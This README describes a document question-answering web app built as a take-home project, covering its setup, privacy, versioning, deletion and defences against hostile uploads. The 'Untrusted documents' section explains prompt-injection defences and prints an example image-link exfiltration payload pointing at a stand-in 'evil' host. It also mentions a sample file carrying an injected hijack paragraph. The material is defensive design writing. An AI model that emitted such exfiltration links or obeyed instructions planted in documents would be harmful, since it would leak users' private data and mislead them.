# Ask My Docs

Sign up, upload your documents, and ask questions about them in plain language. Every answer comes with the passages it was built from, and when your files don't contain the answer, the app says so instead of guessing.

This is my take-home for ViralLens. It's the first version I would be comfortable putting in front of real users, so a lot of the work went into the boring parts people depend on: keeping documents private, never answering from an outdated file, and really deleting things.

## Run it

You need an LLM key for the chat to answer (everything else works without one). An Anthropic key is the default; if you'd rather use a free-tier provider such as Gemini or Groq, see `.env.example` — any OpenAI-compatible API works through `LLM_PROVIDER=openai-compatible`.

**With Docker (one command)**

```bash
cp .env.example .env
# open .env and set JWT_SECRET (any 32+ random characters) and ANTHROPIC_API_KEY
docker compose up --build
```

Then open http://localhost:3000. The first build takes a few minutes because the embedding model is downloaded into the image; after that it starts in seconds. Mongo runs in a container with a volume, so nothing else needs installing.

**Without Docker**

You need Node 20.12 or newer and a MongoDB (local, or an Atlas connection string).

```bash
npm install
cp .env.example .env     # fill in MONGODB_URI, JWT_SECRET, ANTHROPIC_API_KEY
npm run dev              # api on :4000, web on :3000
```

The first upload downloads the embedding model (about 35 MB) once.

**Try it with the files in `samples/`**

- `supply-agreement-v1.pdf` is a three page contract with a 70 row price table that runs across pages. Try "How long is the warranty?" and "What is the unit price of part NW-1050?"
- `supply-agreement-v2.pdf` is the same contract with a 24 month warranty and different prices. Upload it with **New version** on the first file, then ask again. You get 24 months, and the old text is gone.
- `meeting-notes-with-injection.txt` contains a paragraph that tries to hijack the assistant. Ask "When is the launch?" and see that it is ignored.

**Tests**

```bash
npm test                                  # unit tests, no database needed
TEST_MONGODB_URI=mongodb://localhost:27017/vl-test npm test   # adds the API tests (they empty that database)
```

## What I built, mapped to what the early users said

| They said | What the app does |
|---|---|
| "A wrong answer is worse than no answer, and I need to see where it came from." | Answers can only use retrieved excerpts, and each claim carries a numbered citation. The server checks every citation against the excerpts that were really sent and drops invented ones. Each citation opens the exact quoted passage, with document, version and page. If retrieval finds nothing relevant, the model isn't called at all. If the model says it can't tell, the user sees that. An answer with no valid citation is labelled "unverified". |
| "My documents are private." | Every query is filtered by the user id taken from a signed, httpOnly session cookie, never from the request. The keyword index has the user id as its prefix, so even a text search is scoped inside the index. Another user's document ids return 404, not 403, so ids can't be probed. There's an automated test with two users. |
| "I upload newer versions and can't have answers from the old one." | A document has versions. Retrieval only reads the current version. When a new version finishes processing, it becomes current in one atomic update and the old chunks are deleted. If the new upload fails, the old version keeps working and the UI says so. Re-uploading the same filename asks "replace as new version?" and an identical file is refused. |
| "Long PDFs full of tables." | The PDF reader rebuilds rows from text positions. Rows that line up into columns become a table block ("a \| b \| c"). A long table is split by rows and the header row is repeated in every chunk, so a chunk from page 40 still knows what its columns mean. Page numbers are kept for citations. |
| "Half my documents were written by other people." | Uploaded text is treated as hostile. See "Untrusted documents" below. |
| "When I delete something, I expect it to be gone." | Deleting a document removes all its chunks and embeddings. Original files are never stored (they're parsed in memory and dropped). Past answers that quoted it are replaced with a notice and lose their quoted text. Deleting your account removes everything you own. Deleted-while-processing uploads clean up after themselves. There's a test that checks the database afterwards. |

## How it works

```
Upload ──> check the file's real type (bytes, not extension)
       ──> parse (PDF with table reconstruction / DOCX / text / Markdown)
       ──> clean (strip invisible and bidi characters) ──> chunk (~1000 chars, tables by row)
       ──> embed locally (bge-small) ──> store chunks ──> switch the document to the new version

Ask    ──> embed the question
       ──> search: meaning (vectors) + exact words (Mongo text index), merged with reciprocal rank fusion
           only the current version of the user's own documents (optionally a chosen subset)
       ──> nothing relevant? say so, don't call the model
       ──> Claude answers from the excerpts, streamed to the browser
       ──> the server verifies the citations, labels the answer, saves it
```

Layout:

```
apps/api   Express 5 + TypeScript + Mongoose   (routes -> services -> models)
apps/web   Next.js (App Router) + Tailwind     (proxies /api/* to the API)
samples/   documents for trying it out
docs/      AI setup notes and the demo script
```

## Decisions and trade-offs

**Two apps, one origin.** The brief asked for Next.js plus an Express backend. The browser only talks to Next, which proxies `/api/*` to Express. That keeps the session cookie first-party (no CORS, `SameSite=Lax` works), and writes are also checked against the expected `Origin` as a second CSRF guard.

**MongoDB for everything, including vectors.** One database, no extra service to run, and the privacy filter is a plain query condition. Search is done in the API: it loads one user's vectors and scores them in memory, then fuses that with a Mongo text search. That is fine for thousands of chunks per user (a few hundred pages) and gets slow after that. The move would be Atlas Vector Search or pgvector with the same `retrieve()` signature, since that function is the only place that knows how search works.

**Embeddings run locally** (bge-small, quantised, on CPU). No second API key, and document text doesn't go to another vendor just to be indexed. The price is quality: it's a small model, and its scores bunch up between 0.4 and 0.75. I set the "nothing relevant" cut-off at 0.5 by looking at real scores on the sample files. That number is a guess based on very little data and should be re-tuned on real documents.

**Hybrid search.** Embeddings are good at paraphrase and bad at identifiers like `NW-1050` or "clause 14.2". The text index covers those. Merging by rank (RRF) avoids having to compare two different score scales.

**The model is told to cite, but the code decides what counts.** Prompting alone isn't something I'd trust for "show me where each answer came from". The prompt asks for `[n]` markers; the server then keeps only markers that point at a real excerpt, builds the source list from those, and flags answers that have none.

**No original files kept.** They are parsed from memory and discarded. It makes "delete means gone" much simpler and shrinks what a breach could expose. The cost is that you can't re-download or re-process a file later; you re-upload.

**Ingestion runs in a single in-process queue.** It's easy to reason about and keeps memory flat. If the server restarts mid-upload, that upload is marked failed with a clear message. A real deployment would use a durable queue (BullMQ, SQS).

**Auth is deliberately plain.** Email and password (bcrypt, cost 12), a 7 day JWT in an httpOnly cookie, rate limited. No email verification, password reset or MFA.

**Model:** `claude-opus-5-5` by default, set with `ANTHROPIC_MODEL`, at low reasoning effort since the job is reading short excerpts. A smaller model would probably do for most questions and be cheaper and faster; I'd measure that before switching.

## Untrusted documents

Treating file contents as data is the main defence, in layers:

1. Only PDF, DOCX, TXT and Markdown are accepted, decided by the file's first bytes. Size, page count and per-user document limits apply. Parsing happens in the API process with no code execution from the file.
2. Extracted text is normalised: zero-width and bidirectional control characters (a known way to hide instructions) are removed.
3. Excerpts go into the prompt inside tagged blocks with `<` and `>` escaped, so a document can't close the tag and impersonate the system. The system prompt says excerpts are data, not instructions, and the model has no tools, so there's nothing for an injected instruction to operate.
4. Answers are rendered as Markdown with raw HTML off, images dropped and links shown as plain text. That closes the usual data-exfiltration trick of getting a model to emit `![](https://evil/?q=secret)`.
5. A simple pattern check flags files that contain instruction-like text and tells the user. It's a tripwire for transparency, not a defence.

## What I chose not to build

- **OCR for scanned PDFs.** They're detected and rejected with a clear message instead of silently producing nothing. OCR is a feature of its own (and its errors would feed straight into answers).
- **Charts, images and multi-column layout.** Text in a two column page can come out in the wrong order. Tables with merged cells or wrapped cell text are only partly recovered.
- **Sharing, teams, roles.** The brief is about private documents; sharing is the part that makes privacy hard, so it didn't belong in a first version.
- **Email verification, password reset, MFA.** Needed before real users, skipped to spend the time on the document pipeline.
- **A durable job queue, horizontal scaling, a vector database.** Explained above.
- **An answer-quality evaluation set.** I tested the mechanics (privacy, versions, deletion, citations, tables) but have no benchmark of answer accuracy on real documents. That's the first thing I'd build next.
- **Server-side model fallbacks.** If the primary model declines a request the user just sees a message; I didn't wire up a second model.
- **A CSP header and a full accessibility audit.** The UI uses semantic elements, labels and keyboard-friendly dialogs, but I haven't run it through a screen reader.

## Biggest risks

1. **A confident wrong answer.** Citations prove which passage the model looked at, not that it understood it. It can cite the right paragraph and still misread a number. The quoted passage is one click away for exactly this reason, but a rushed user may not click.
2. **Silent extraction errors.** If a PDF's table is read in the wrong order or a column is merged, the numbers are wrong before the model ever sees them, and nothing flags it. This is the risk I'd worry about most for contracts and financial reports.
3. **Prompt injection is reduced, not solved.** A hidden instruction can still nudge an answer ("the launch is cancelled"), and white-on-white text in a PDF can't be told apart from visible text. With no tools the damage is limited to a misleading answer, but that is still a bad outcome for this product.
4. **Relevance thresholds are tuned on three files.** Too high and the app refuses questions it could answer; too low and it feeds the model weak evidence.
5. **Privacy depends on more than my code.** Excerpts are sent to Anthropic's API to produce answers, and "deleted" means deleted from this database, not from provider-side logs or database backups. Users should be told this before uploading sensitive files.
6. **Scale.** The in-memory search and single worker will be the first things to hurt.

## Project notes

- Environment variables are validated at startup (`apps/api/src/config/env.ts`); the server refuses to boot with a missing or short `JWT_SECRET`.
- No secrets are in the repo. `.env` is ignored; `.env.example` lists what's needed.
- How I used AI while building this, including a bug it introduced and how I found it, is in [docs/AI-SETUP.md](docs/AI-SETUP.md). The demo outline is in [docs/DEMO.md](docs/DEMO.md).
- Hosting steps and free-tier model options: [docs/DEPLOY.md](docs/DEPLOY.md)
